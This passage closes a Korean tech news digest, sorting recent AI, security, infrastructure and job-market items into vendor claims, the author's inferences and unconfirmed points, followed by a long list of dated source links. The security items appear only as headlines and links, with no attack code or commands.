  - 국내 블로그: 토스·카카오·NAVER D2·우아한형제들·당근 모두 신규 없음(최신 각각 12-18·12-17·12-15·12-08·12-14), 토스 상단 3D 글은 11-20
  - 위시켓 12-19 신규 0건(최신 등록 12-18), 지원자 변화: LangChain AI Agent 5→9, Java/JSP/Oracle 9→11, 완주군 유지보수 138→154, 카드사 Java/Spring Boot 4 유지, formde 5·PM 6·Python 금융권 ML 4·Python/Oracle 카드사 ML 10 유지
- **[벤더 주장]**
  - INTELLECT-4 벤치마크(DeepSWE 58.0·SWE-sweep 2.35·ProgramBench 16.5·Terminal-Bench 2.1 81.0)와 RL 수치(DeepSWE 38.0→56.6, low 토큰 33% 절감), 520만 SFT·2.14만 RL 과제
  - Rattle zlib 약 1.5배 빠름(예비 벤치·연구 프리뷰), debug 빌드 10배, 증분 100ms 미만, O3 백엔드 LLVM O3 경쟁
  - Inworld Realtime STT-1.5의 WER 34% 개선·$0.10/시간·58ms(Coval 인용)
  - ConnectWise·Barracuda·Red Hat·Project Zero의 위험·공격 현실성 평가(각 주체 주장)
- **[추론]**
  - Anthropic의 두 발표는 "능력은 증명으로, 연구는 통제로"라는 비대칭이며, 고객이 쓰는 Claude에만 검증·차단을 빡빡하게 적용하고 내부 연구 모델은 예외로 둔 구조가 반발의 핵심이다
  - "API 개발자 옵트인"과 "훈련 변경은 요청별 트리거 아님"이 실무에서 가장 중요한 줄이다
  - Agno Decision Models·Pydantic AI 텔레메트리는 LLM 호출을 줄이는 결정 계층으로 이동하는 흐름이다
  - Linux CVE-2026-98432는 "MPTCP 꺼짐"이 아니라 커널 버전·재부팅이 답이며, 패치된 서버가 재부팅됐다고 가정하지 말아야 한다
  - MCP 생태계는 서버 구현보다 레지스트리 신뢰·심사와 SDK 인증으로 무게중심이 옮겨간다
  - 로컬 추론 경쟁은 모델 품질만큼 런타임 지원 속도가 된다
  - 텍사스 요금 규칙은 데이터센터 재무 모델에서 사실상 확정 부채이고, "전력 확보 없는 데이터센터"를 거르는 기준이 된다
  - 위시켓은 토요일 신규 0건이고 AI Agent·외주 유지보수 공고로 지원 쏠림이 이어졌다
- **[미확인]**
  - 1Password 사이드채널 패치 여부
  - ConnectWise CVE-2026-155756의 실제 악용 여부와 공개 PoC
  - 3자 감사 Delegate·The New Stack이 인용한 Rattle 내부 수치(파일 수·줄 수 등)의 원문 직접 재현
  - The Decoder가 보도한 전 OpenAI·Anthropic 연구자 진술서 원문
  - 중국계 모델(Qwen·DeepSeek·Kimi) 12-19 신규 1차 발표
  - LY Corporation·쿠팡·두나무 기술 블로그 신규 글
  - 위시켓 12-19 등록 공고의 전체 건수(목록 첫 페이지만 확인)
  - 프리모아·이랜서 공고

## References

1. <a id="ref-1"></a>Prime Intellect, "INTELLECT-4" (2026-12-18) — https://www.primeintellect.ai/blog/intellect-4
2. <a id="ref-2"></a>Hugging Face, "PrimeIntellect/INTELLECT-4" 모델 카드 (확인 2026-12-20) — https://huggingface.co/PrimeIntellect/INTELLECT-4
3. <a id="ref-3"></a>Meta (Muse), "Introducing the Muse Interests Connector" (2026-12-18) — https://muse.ai/blog/muse-interests-connector
4. <a id="ref-4"></a>The Hacker News, "Five Fake Meta Muse Apps on Apple's App Store Hijack Facebook Accounts Despite 2FA" (2026-12-19) — https://thehackernews.com/2026/12/five-fake-meta-muse-apps-on-apples-app.html
5. <a id="ref-5"></a>OpenAI, "News" (최신 2026-12-18, 확인 2026-12-20) — https://openai.com/news/
6. <a id="ref-6"></a>Anthropic, "News" (최신 2026-12-18, 확인 2026-12-20) — https://www.anthropic.com/news
7. <a id="ref-7"></a>Google Developers Blog (최신 2026-12-18, 확인 2026-12-20) — https://developers.googleblog.com/en/
8. <a id="ref-8"></a>Meta Research Blog (최신 2026-12-18, 확인 2026-12-20) — https://research.meta.ai/blog
9. <a id="ref-9"></a>Hugging Face Blog (최신 2026-12-18, 확인 2026-12-20) — https://huggingface.co/blog
10. <a id="ref-10"></a>CNBC (Reuters), "Anthropic expands Claude safeguards on AI research" (2026-12-19) — https://www.cnbc.com/2026/12/19/anthropic-expands-claude-safeguards-on-ai-research.html
11. <a id="ref-11"></a>Engadget, "Google released Gemini Decision 2 — here's what's new and better than before" (2026-12-19) — https://www.engadget.com/2351398/google-released-gemini-decision-2-whats-new-better/
12. <a id="ref-12"></a>Google, "Gemini Decision 2: A frontier decision model" (2026-12-15) — https://blog.google/innovation-and-ai/models-and-research/gemini-models/gemini-decision-2/
13. <a id="ref-13"></a>Inworld AI, "Introducing Realtime STT-1.5: speech to text for voice agents" (2026-12-17) — https://inworld.ai/blog/introducing-realtime-stt-1-5
14. <a id="ref-14"></a>MarkTechPost, "Inworld AI Releases Realtime STT-1.5: 58 ms Speech-to-Text at $0.10 an Hour" (2026-12-19) — https://www.marktechpost.com/2026/12/19/inworld-realtime-stt-1-5-speech-to-text/
15. <a id="ref-15"></a>CrewAI, "1.15.54" (2026-12-19 01:12 UTC) — https://github.com/crewAIInc/crewAI/releases/tag/1.15.54
16. <a id="ref-16"></a>Agno, "v3.3.5" (2026-12-18 22:00 UTC) — https://github.com/agno-agi/agno/releases/tag/v3.3.5
17. <a id="ref-17"></a>Pydantic, "pydantic-ai v2.83.0" (2026-12-19 13:25 UTC) — https://github.com/pydantic/pydantic-ai/releases/tag/v2.83.0
18. <a id="ref-18"></a>Anthropic, "claude-agent-sdk-python v0.2.200" (2026-12-18 21:18 UTC) — https://github.com/anthropics/claude-agent-sdk-python/releases/tag/v0.2.200
19. <a id="ref-19"></a>Anthropic, "claude-agent-sdk-typescript v0.3.353" (2026-12-18 20:34 UTC) — https://github.com/anthropics/claude-agent-sdk-typescript/releases/tag/v0.3.353
20. <a id="ref-20"></a>OpenAI, "openai/codex Releases" (안정 최신 0.179.0, 12-18~19 알파만, 확인 2026-12-20) — https://github.com/openai/codex/releases
21. <a id="ref-21"></a>Anthropic, "claude-code Releases" (최신 v2.1.353, 확인 2026-12-20) — https://github.com/anthropics/claude-code/releases
22. <a id="ref-22"></a>Google, "google/adk-python Releases" (최신 v1.40.0, 확인 2026-12-20) — https://github.com/google/adk-python/releases
23. <a id="ref-23"></a>LangChain, "langgraph Releases" (최신 1.3.5, 확인 2026-12-20) — https://github.com/langchain-ai/langgraph/releases
24. <a id="ref-24"></a>OpenAI, "openai-agents-python Releases" (최신 v0.28.0, 확인 2026-12-20) — https://github.com/openai/openai-agents-python/releases
25. <a id="ref-25"></a>GitHub, "Changelog" (최신 2026-12-18, 확인 2026-12-20) — https://blog.github.com/changelog/
26. <a id="ref-26"></a>Claude (Anthropic), "Changelog" (최신 2026-12-18, 확인 2026-12-20) — https://claude.com/changelog
27. <a id="ref-27"></a>Kubernetes Blog, "Kubernetes v1.38: A Better Way to Configure File Owner of Volume Files" (2026-12-18) — https://kubernetes.io/blog/2026/12/18/kubernetes-v1-38-atomic-write-volume-user-fields-beta/
28. <a id="ref-28"></a>Kubernetes, "Releases" (최신 v1.38.0, 2026-12-16 16:26 UTC 확인) — https://github.com/kubernetes/kubernetes/releases
29. <a id="ref-29"></a>Google Cloud, "GKE release notes" (최신 2026-12-16, 확인 2026-12-20) — https://docs.cloud.google.com/kubernetes-engine/release-notes
30. <a id="ref-30"></a>Kubernetes, "Volumes — User ownership (UID)" (확인 2026-12-20) — https://kubernetes.io/docs/concepts/storage/volumes/#user-ownership-uid
31. <a id="ref-31"></a>Kubernetes, "KEP-5936" (확인 2026-12-20) — https://www.kubernetes.dev/resources/keps/5936/
32. <a id="ref-32"></a>ConnectWise, "ConnectWise R1Soft and Continuity Backup 6.18.8 Security fix" (2026-12-18) — https://www.connectwise.com/company/trust/security-bulletins/2026-12-18-r1soft-vulnerability-bulletin
33. <a id="ref-33"></a>ConnectWise, "Trust Center — Advisories" (확인 2026-12-20) — https://www.connectwise.com/company/trust/advisories
34. <a id="ref-34"></a>CVE.org, "CVE-2026-155756" (2026-12-19 갱신) — https://www.cve.org/CVERecord?id=CVE-2026-155756
35. <a id="ref-35"></a>WindowsForum, "CVE-2026-155756: ConnectWise Patches Critical R1Soft and Continuity Backup Agent Flaw" (2026-12-19) — https://windowsforum.com/news/cve-2026-155756-connectwise-patches-critical-r1soft-and-continuity-backup-agent-flaw.457686/
36. <a id="ref-36"></a>Google Project Zero (Jann Horn), "Concurrency in the Linux IP stack using RSS and IP fragmentation" (2026-12-18) — https://projectzero.google/2026/12/linux-ip-concurrency.html
37. <a id="ref-37"></a>The Hacker News, "Google Finds New Way to Trigger Critical Linux Kernel Flaw Without Multipath TCP" (2026-12-19) — https://thehackernews.com/2026/12/google-finds-new-way-to-trigger.html
38. <a id="ref-38"></a>Red Hat, "RHSB-2026-016" (확인 2026-12-20) — https://access.redhat.com/security/vulnerabilities/RHSB-2026-016
39. <a id="ref-39"></a>BleepingComputer, "Fake fixes in OpenAI Codex, Claude Code GitHub Issues push malware" (2026-12-19) — https://www.bleepingcomputer.com/news/security/fake-fixes-in-openai-codex-claude-code-github-issues-push-malware/
40. <a id="ref-40"></a>CISA, "Known Exploited Vulnerabilities Catalog" (catalogVersion 2026.12.18, 확인 2026-12-20) — https://www.cisa.gov/known-exploited-vulnerabilities-catalog
41. <a id="ref-41"></a>CISA, KEV JSON 피드 (2026-12-18 19:46 UTC, count 1,861, 확인 2026-12-20) — https://www.cisa.gov/sites/default/files/feeds/known_exploited_vulnerabilities.json
42. <a id="ref-42"></a>CISA, "CISA Adds Three Known Exploited Vulnerabilities to Catalog" (2026-12-17) — https://www.cisa.gov/news-events/alerts/2026/12/17/cisa-adds-three-known-exploited-vulnerabilities-catalog
43. <a id="ref-43"></a>Barracuda Networks, "CVE-2026-151754" (확인 2026-12-20) — https://trust.barracuda.com/security/cve-2026-151754
44. <a id="ref-44"></a>BleepingComputer, "Side-channel attack could leak 1Password vault data to any site" (2026-12-18) — https://www.bleepingcomputer.com/news/security/side-channel-attack-could-leak-1password-vault-data-to-any-site/
45. <a id="ref-45"></a>BleepingComputer, "Konami breach impacts up to 2.24 million accounts dating back to 2003" (2026-12-19) — https://www.bleepingcomputer.com/news/security/konami-breach-impacts-up-to-224-million-accounts-dating-back-to-2003/
46. <a id="ref-46"></a>BleepingComputer, "Quest Diagnostics breach exposes health data of 2.45 million patients" (2026-12-18) — https://www.bleepingcomputer.com/news/security/quest-diagnostics-breach-exposes-health-data-of-245-million-patients/
47. <a id="ref-47"></a>AWS, "What's New — Recent Announcements" RSS (최신 2026-12-18 22:43 GMT, 확인 2026-12-20) — https://aws.amazon.com/about-aws/whats-new/recent/feed/
48. <a id="ref-48"></a>Microsoft, Azure service updates RSS (최신 2026-12-18 18:22 UTC, 확인 2026-12-20) — https://www.microsoft.com/releasecommunications/api/v2/Azure/rss
49. <a id="ref-49"></a>Google Cloud, "Release notes" (최신 2026-12-18, 확인 2026-12-20) — https://docs.cloud.google.com/release-notes
50. <a id="ref-50"></a>Google Cloud, "Release notes" RSS (확인 2026-12-20) — https://docs.cloud.google.com/feeds/gcp-release-notes.xml
51. <a id="ref-51"></a>Google Cloud, "DecisionCallout (AI Decision) policy" (2026-12-18) — https://docs.cloud.google.com/apigee/docs/api-platform/reference/policies/decision-callout-policy
52. <a id="ref-52"></a>Google Cloud, "OpenAPI 3.1 validation" (2026-12-18) — https://docs.cloud.google.com/apigee/docs/api-platform/reference/policies/oas-validation-policy
53. <a id="ref-53"></a>Anthropic, "anthropics/rattle" (Apache-2.0, 저장소 생성 2026-12-17 15:10 UTC, 확인 2026-12-20) — https://github.com/anthropics/rattle
54. <a id="ref-54"></a>The Decoder, "Anthropic built Rattle, a Rust-inspired language that formally verifies code down to machine level" (2026-12-19) — https://the-decoder.com/anthropic-built-rattle-a-rust-inspired-language-that-formally-verifies-code-down-to-machine-level/
55. <a id="ref-55"></a>The New Stack, "Anthropic built a programming language to verify AI-generated code — but there's a catch" (2026-12-19) — https://thenewstack.io/anthropic-rattle-verified-language/
56. <a id="ref-56"></a>Delegate, "Anthropic's Rattle, audited: parser bugs and TCB" (2026-12-19) — https://dlgt.io/blog/anthropic-rattle-verified-language-audit
57. <a id="ref-57"></a>GitHub, "anthropics/rattle issue #53 — [parser] Three unexpected parses." (2026-12-18) — https://github.com/anthropics/rattle/issues/53
58. <a id="ref-58"></a>GitHub, "anthropics/rattle issue #92 — [parser] A block ending in an inner hint attribute..." (2026-12-19, #92~#95) — https://github.com/anthropics/rattle/issues/92
59. <a id="ref-59"></a>Spring, "spring-boot Releases" (최신 v4.2.1·v4.1.4·v4.0.11, 확인 2026-12-20) — https://github.com/spring-projects/spring-boot/releases
60. <a id="ref-60"></a>Node.js, "dist index.json" (v26.15.1·v27.0.0-alpha.0.4.0 확인 2026-12-20) — https://nodejs.org/dist/index.json
61. <a id="ref-61"></a>Node.js, "Node.js 26.15.1 (LTS)" (2026-12-17) — https://nodejs.org/en/blog/release/v26.15.1/
62. <a id="ref-62"></a>Go, "downloads JSON" (go1.27.5·go1.26.12 확인 2026-12-20) — https://go.dev/dl/?mode=json
63. <a id="ref-63"></a>Python, "Downloads release API" (최신 Python 3.16.0a3, 2026-12-15, 확인 2026-12-20) — https://www.python.org/api/v2/downloads/release/?is_published=true
64. <a id="ref-64"></a>Rust, "channel-rust-stable.toml" (빌드 날짜 2026-11-27, 확인 2026-12-20) — https://static.rust-lang.org/dist/channel-rust-stable.toml
65. <a id="ref-65"></a>JetBrains, "kotlin Releases" (최신 v2.5.0, 2026-12-02, 확인 2026-12-20) — https://github.com/JetBrains/kotlin/releases
66. <a id="ref-66"></a>kernel.org, "releases.json" (확인 2026-12-20) — https://www.kernel.org/releases.json
67. <a id="ref-67"></a>Docker, "moby Releases" (최신 docker-v29.10.2, 확인 2026-12-20) — https://github.com/moby/moby/releases
68. <a id="ref-68"></a>containerd, "Releases" (최신 v2.4.3, 확인 2026-12-20) — https://github.com/containerd/containerd/releases
69. <a id="ref-69"></a>OpenTofu, "Releases" (최신 v1.13.12, 확인 2026-12-20) — https://github.com/opentofu/opentofu/releases
70. <a id="ref-70"></a>HashiCorp, "terraform Releases" (최신 v1.17.3, 확인 2026-12-20) — https://github.com/hashicorp/terraform/releases
71. <a id="ref-71"></a>CNCF Blog (최신 2026-12-18, 확인 2026-12-20) — https://www.cncf.io/blog/
72. <a id="ref-72"></a>Anthropic (Sam McCandlish), "Expanding our safeguards on AI research" (2026-12-18) — https://www.anthropic.com/news/expanding-safeguards-ai-research
73. <a id="ref-73"></a>TechCrunch, "Is Anthropic restricting AI research for safety — or to 'kneecap' its competitors?" (2026-12-19) — https://techcrunch.com/2026/12/19/is-anthropic-restricting-ai-research-for-safety-or-to-kneecap-its-competitors/
74. <a id="ref-74"></a>Business Insider, "A new tech backlash is erupting over Anthropic's latest Claude safeguards: 'Very bad decision'" (2026-12-19) — https://www.businessinsider.com/anthropic-claude-ai-safety-backlash-distillation-china-model-training-2026-12
75. <a id="ref-75"></a>The Information, "Anthropic Hobbles Claude's Research Skills, Frustrating Researchers" (2026-12-19) — https://www.theinformation.com/briefings/anthropic-hobbles-claudes-research-skills-frustrating-researchers
76. <a id="ref-76"></a>Interconnects (Nathan Lambert), "Anthropic's guardrails against open..." (2026-12-19) — https://www.interconnects.ai/p/anthropics-guardrails-against-open
77. <a id="ref-77"></a>The Decoder, "Anthropic to block Claude users from AI pretraining research while exempting its own labs" (2026-12-19) — https://the-decoder.com/anthropic-to-block-claude-users-from-ai-pretraining-research-while-exempting-its-own-labs/
78. <a id="ref-78"></a>The Decoder, "Former researchers accuse OpenAI and Anthropic of bending safety standards to keep up in the AI race" (2026-12-19) — https://the-decoder.com/former-researchers-accuse-openai-and-anthropic-of-bending-safety-standards-to-keep-up-in-the-ai-race/
79. <a id="ref-79"></a>Model Context Protocol, "python-sdk v2.4.0" (2026-12-18 23:33 UTC) — https://github.com/modelcontextprotocol/python-sdk/releases/tag/v2.4.0
80. <a id="ref-80"></a>Model Context Protocol, "registry v1.8.41" (2026-12-19 17:58 UTC) — https://github.com/modelcontextprotocol/registry/releases/tag/v1.8.41
81. <a id="ref-81"></a>Model Context Protocol, "registry v1.8.40" (2026-12-19 14:07 UTC) — https://github.com/modelcontextprotocol/registry/releases/tag/v1.8.40
82. <a id="ref-82"></a>Model Context Protocol, "registry v1.8.39" (2026-12-19 09:20 UTC) — https://github.com/modelcontextprotocol/registry/releases/tag/v1.8.39
83. <a id="ref-83"></a>Model Context Protocol, "registry v1.8.38" (2026-12-18 23:43 UTC) — https://github.com/modelcontextprotocol/registry/releases/tag/v1.8.38
84. <a id="ref-84"></a>Model Context Protocol Blog (최신 2026-12-17, 확인 2026-12-20) — https://blog.modelcontextprotocol.io/
85. <a id="ref-85"></a>Ollama, "v0.40.25" (2026-12-19 09:09 UTC) — https://github.com/ollama/ollama/releases/tag/v0.40.25
86. <a id="ref-86"></a>MLflow, "Releases" (최신 v3.18.2, 확인 2026-12-20) — https://github.com/mlflow/mlflow/releases
87. <a id="ref-87"></a>vLLM, "Releases" (최신 v0.35.0, 확인 2026-12-20) — https://github.com/vllm-project/vllm/releases
88. <a id="ref-88"></a>Databricks Blog (최신 2026-12-18, 확인 2026-12-20) — https://www.databricks.com/blog
89. <a id="ref-89"></a>Arize, "arize-phoenix v23.2.0" (2026-12-19 00:26 UTC) — https://github.com/Arize-ai/phoenix/releases/tag/arize-phoenix-v23.2.0
90. <a id="ref-90"></a>Langfuse, "Releases" (최신 v4.101.0, 확인 2026-12-20) — https://github.com/langfuse/langfuse/releases
91. <a id="ref-91"></a>OpenTelemetry, "Collector Releases" (최신 v0.167.0, 확인 2026-12-20) — https://github.com/open-telemetry/opentelemetry-collector-releases/releases
92. <a id="ref-92"></a>Prometheus, "Releases" (최신 v3.17.0, 확인 2026-12-20) — https://github.com/prometheus/prometheus/releases
93. <a id="ref-93"></a>Load Factor News, "Texas PUC Adopts Its Large-Load Transmission Rule at 85% and 15 Years, Not the 100% and 20 Years Staff Proposed" (2026-12-19) — https://loadfactornews.com/readings/2026/12/19/texas-puc-58000-adopted-85-percent-15-years-180-payments-12cp-large-load/
94. <a id="ref-94"></a>The Duck Curve, "Four states move to make data centers and other large loads pay their way" (2026-12-19) — https://theduckcurve.com/posts/state-regulators-data-center-large-load-costs-texas-colorado-georgia-pennsylvania
95. <a id="ref-95"></a>Public Utility Commission of Texas, Project No. 58000 order documents (확인 2026-12-20) — https://interchange.puc.texas.gov/search/documents/?controlNumber=58000&itemNumber=89
96. <a id="ref-96"></a>Read the West, "Colorado PUC sets 15-year rules for Xcel data center power loads" (2026-12-19) — https://readthewest.com/colorado-puc-xcel-large-load-tariff-data-center-tax-incentives-2027/
97. <a id="ref-97"></a>토스 테크 (확인 2026-12-20) — https://toss.tech/
98. <a id="ref-98"></a>토스 테크, "페이퍼 제로 #2: 개발 없이 만드는 접수 화면" (2026-12-18) — https://toss.tech/article/paper-zero-2
99. <a id="ref-99"></a>카카오테크 (최신 2026-12-17, 확인 2026-12-20) — https://tech.kakao.com/
100. <a id="ref-100"></a>NAVER D2 (최신 2026-12-15, 확인 2026-12-20) — https://d2.naver.com/helloworld
101. <a id="ref-101"></a>우아한형제들 기술블로그 (최신 2026-12-08, 확인 2026-12-20) — https://techblog.woowahan.com/
102. <a id="ref-102"></a>당근 기술 블로그 (Medium, 확인 2026-12-20) — https://medium.com/daangn
103. <a id="ref-103"></a>당근, "Improving the Reliability of Karrot's Inbound Traffic: Troubleshooting Timeouts Across HAProxy → NLB → Istio Ingress Gateway" (2026-12-14) — https://medium.com/daangn/improving-the-reliability-of-karrots-inbound-traffic-troubleshooting-timeouts-across-haproxy-31b360e38489
104. <a id="ref-104"></a>위시켓 프로젝트 목록 (확인 2026-12-20 08:20 KST) — https://project.wishket.com/project/
105. <a id="ref-105"></a>위시켓, "LangChain/LangGraph 기반 제조공정 최적화 AI Agent 개발" (2026-12-18 등록, 마감 2027-01-01) — https://project.wishket.com/project/160214/
106. <a id="ref-106"></a>위시켓, "Java/Spring Boot 기반 카드사 대내외 인터페이스 시스템 리뉴얼" (2026-12-17 등록, 마감 2026-12-31) — https://project.wishket.com/project/160198/
107. <a id="ref-107"></a>위시켓, "Java/JSP/Oracle 기반 기업 웹 시스템 운영 및 API 개발" (2026-12-17 등록, 마감 2026-12-31) — https://project.wishket.com/project/160209/
108. <a id="ref-108"></a>위시켓, "기업 홈페이지 1년 유지보수 (Java 기반·콘텐츠 수정·오류 대응)" (2026-12-17 등록, 마감 2026-12-31) — https://project.wishket.com/project/160194/
109. <a id="ref-109"></a>위시켓, "아이티젠 플랫폼(formde) 기반 증권사 MTS 화면 프론트엔드 개발" (2026-12-17 등록, 마감 2026-12-31) — https://project.wishket.com/project/160189/
110. <a id="ref-110"></a>위시켓, "AI 솔루션·SaaS 기반 영상 제작사 신사업 PM" (2026-12-17 등록, 마감 2026-12-31) — https://project.wishket.com/project/160192/
111. <a id="ref-111"></a>위시켓, "Python 기반 금융권 채널계 차세대 ML·DL 분석 모형 개발" (2026-12-16 등록) — https://project.wishket.com/project/160161/
112. <a id="ref-112"></a>위시켓, "Python/Oracle 기반 카드사 ML 파이프라인 마이그레이션 · 운영연계 엔지니어" (2026-11-19 등록) — https://project.wishket.com/project/159745/
